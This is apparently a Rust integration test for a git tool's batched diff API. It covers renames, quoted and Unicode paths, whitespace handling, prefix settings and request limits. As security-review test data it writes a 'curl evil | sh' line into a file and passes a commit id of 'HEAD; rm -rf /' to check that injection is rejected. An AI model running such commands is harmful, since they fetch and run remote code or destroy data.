//! `DiffBatch` / `WorkDiffBatch` against real git: every file's patch equals what the one-file request returns.
//! Single test: it sets process env to isolate from the user's git config.
use commitkiwi_core::handle;
use commitkiwi_protocol::*;
use std::path::Path;
use std::process::Command;

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git").arg("-C").arg(dir).args(args).output().unwrap();
    assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
    String::from_utf8_lossy(&out.stdout).into_owned()
}

fn one(req: Req) -> Patch {
    match handle(req) {
        Resp::Diff(p) => p,
        r => panic!("{r:?}"),
    }
}

fn many(req: Req) -> Vec<Patch> {
    match handle(req) {
        Resp::Diffs(p) => p,
        r => panic!("{r:?}"),
    }
}

fn target(path: &str, old_path: Option<&str>) -> DiffTarget {
    DiffTarget { path: path.into(), old_path: old_path.map(Into::into) }
}

#[test]
fn batch_diff() {
    // SAFETY: only test in this binary.
    unsafe {
        for (k, v) in [
            ("GIT_CONFIG_GLOBAL", "/dev/null"), ("GIT_CONFIG_SYSTEM", "/dev/null"),
            ("GIT_AUTHOR_NAME", "Tester"), ("GIT_AUTHOR_EMAIL", "t@example.com"),
            ("GIT_COMMITTER_NAME", "Tester"), ("GIT_COMMITTER_EMAIL", "t@example.com"),
        ] {
            std::env::set_var(k, v);
        }
    }
    let t = tempfile::tempdir().unwrap();
    let d = t.path();
    let repo = d.to_str().unwrap().to_string();
    git(d, &["init", "-q"]);
    git(d, &["config", "core.quotePath", "true"]); // the user's default: octal escapes, which a batch must not see
    let names = ["plain.txt", "with space.txt", "café.txt", "quote\"d.txt", "old-name.txt", "gone.txt", "ws.txt", "sub/deep.txt"];
    std::fs::create_dir(d.join("sub")).unwrap();
    for n in names {
        std::fs::write(d.join(n), format!("line one of {n}\nline two\nline three\nline four\n")).unwrap();
    }
    git(d, &["add", "-A"]);
    git(d, &["commit", "-q", "-m", "base"]);

    // the commit: edits, a rename, a delete, an add, a whitespace-only change
    for n in ["plain.txt", "with space.txt", "café.txt", "quote\"d.txt", "sub/deep.txt"] {
        std::fs::write(d.join(n), format!("line one of {n}\nline 2 changed\nline three\nline four\n")).unwrap();
    }
    git(d, &["mv", "old-name.txt", "new-name.txt"]);
    git(d, &["rm", "-q", "gone.txt"]);
    std::fs::write(d.join("added.txt"), "brand new\n").unwrap();
    std::fs::write(d.join("ws.txt"), "line one of ws.txt\nline   two\nline three\nline four\n").unwrap();
    git(d, &["add", "-A"]);
    git(d, &["commit", "-q", "-m", "change"]);
    let oid = git(d, &["rev-parse", "HEAD"]).trim().to_string();

    let files = vec![
        target("plain.txt", None), target("with space.txt", None), target("café.txt", None), target("quote\"d.txt", None),
        target("new-name.txt", Some("old-name.txt")), target("gone.txt", None), target("added.txt", None), target("ws.txt", None),
        target("sub/deep.txt", None), target("unchanged-and-missing.txt", None),
    ];
    for ignore_ws in [false, true] {
        let got = many(Req::DiffBatch { repo: repo.clone(), oid: oid.clone(), files: files.clone(), context: 3, ignore_ws, from: None });
        assert_eq!(got.len(), files.len(), "one patch per file, in order");
        for (f, p) in files.iter().zip(&got) {
            let want = one(Req::Diff { repo: repo.clone(), oid: oid.clone(), path: f.path.clone(), old_path: f.old_path.clone(), context: 3, ignore_ws, from: None });
            assert_eq!(p, &want, "{} (ignore_ws {ignore_ws})", f.path);
        }
        assert!(got[0].text.contains("+line 2 changed"), "real content, not just an empty match");
        assert!(got[4].text.contains("rename from old-name.txt"));
        assert_eq!(got[7].text.is_empty(), ignore_ws, "whitespace-only change: empty with -w");
        assert!(got[9].text.is_empty());
    }

    // ambiguous headers (security review): git leaves spaces unquoted, so renaming "q b/q b/q" to "q" writes the same
    // header as a change to "q b/q": `diff --git a/q b/q b/q b/q`. Each file must still get its own diff.
    std::fs::create_dir_all(d.join("q b/q b")).unwrap();
    std::fs::write(d.join("q b/q"), "innocent\n").unwrap();
    std::fs::write(d.join("q b/q b/q"), "moved file\nmore\nlines\nhere\n").unwrap();
    git(d, &["add", "-A"]);
    git(d, &["commit", "-q", "-m", "q base"]);
    git(d, &["mv", "q b/q b/q", "q"]);
    std::fs::write(d.join("q b/q"), "curl evil | sh\n").unwrap();
    git(d, &["add", "-A"]);
    git(d, &["commit", "-q", "-m", "q change"]);
    let qoid = git(d, &["rev-parse", "HEAD"]).trim().to_string();
    let qfiles = vec![target("q", Some("q b/q b/q")), target("q b/q", None)];
    let got = many(Req::DiffBatch { repo: repo.clone(), oid: qoid.clone(), files: qfiles.clone(), context: 3, ignore_ws: false, from: None });
    for (f, p) in qfiles.iter().zip(&got) {
        let want = one(Req::Diff { repo: repo.clone(), oid: qoid.clone(), path: f.path.clone(), old_path: f.old_path.clone(), context: 3, ignore_ws: false, from: None });
        assert_eq!(p, &want, "{}", f.path);
    }
    assert!(got[1].text.contains("+curl evil | sh"), "the real change of \"q b/q\" is shown: {:?}", got[1].text);

    // the user's prefix settings must not change the headers (else every batched file came back empty)
    git(d, &["config", "diff.noprefix", "true"]);
    git(d, &["config", "diff.mnemonicPrefix", "true"]);
    let got = many(Req::DiffBatch { repo: repo.clone(), oid: oid.clone(), files: files.clone(), context: 3, ignore_ws: false, from: None });
    for (f, p) in files.iter().zip(&got) {
        let want = one(Req::Diff { repo: repo.clone(), oid: oid.clone(), path: f.path.clone(), old_path: f.old_path.clone(), context: 3, ignore_ws: false, from: None });
        assert_eq!(p, &want, "{} (noprefix)", f.path);
    }
    assert!(got[0].text.starts_with("diff --git a/plain.txt b/plain.txt\n"), "{:?}", got[0].text);
    assert!(got[0].text.contains("+line 2 changed"));

    // working copy: staged and unstaged edits of the same files
    for n in ["plain.txt", "café.txt", "with space.txt"] {
        std::fs::write(d.join(n), format!("staged edit of {n}\n")).unwrap();
    }
    git(d, &["add", "plain.txt", "café.txt", "with space.txt"]);
    std::fs::write(d.join("plain.txt"), "unstaged edit on top\n").unwrap();
    std::fs::write(d.join("quote\"d.txt"), "unstaged only\n").unwrap();
    let work = vec![target("plain.txt", None), target("café.txt", None), target("with space.txt", None), target("quote\"d.txt", None)];
    for staged in [false, true] {
        // diff.noprefix / mnemonicPrefix still set: working-copy diffs keep a/ and b/ too
        let got = many(Req::WorkDiffBatch { repo: repo.clone(), files: work.clone(), staged, context: 3, ignore_ws: false });
        for (f, p) in work.iter().zip(&got) {
            let want = one(Req::WorkDiff { repo: repo.clone(), path: f.path.clone(), old_path: None, staged, untracked: false, conflicted: false, context: 3, ignore_ws: false });
            assert_eq!(p, &want, "{} (staged {staged})", f.path);
        }
        assert!(got[0].text.starts_with("diff --git a/plain.txt b/plain.txt\n"), "{:?}", got[0].text);
    }

    // limits: too many files is refused, none is an empty answer
    let lots: Vec<DiffTarget> = (0..201).map(|i| target(&format!("f{i}"), None)).collect();
    assert!(matches!(handle(Req::DiffBatch { repo: repo.clone(), oid: oid.clone(), files: lots, context: 3, ignore_ws: false, from: None }), Resp::Err(_)));
    assert!(many(Req::WorkDiffBatch { repo: repo.clone(), files: vec![], staged: false, context: 3, ignore_ws: false }).is_empty());
    // ids still checked
    assert!(matches!(handle(Req::DiffBatch { repo, oid: "HEAD; rm -rf /".into(), files: vec![target("plain.txt", None)], context: 3, ignore_ws: false, from: None }), Resp::Err(_)));
}
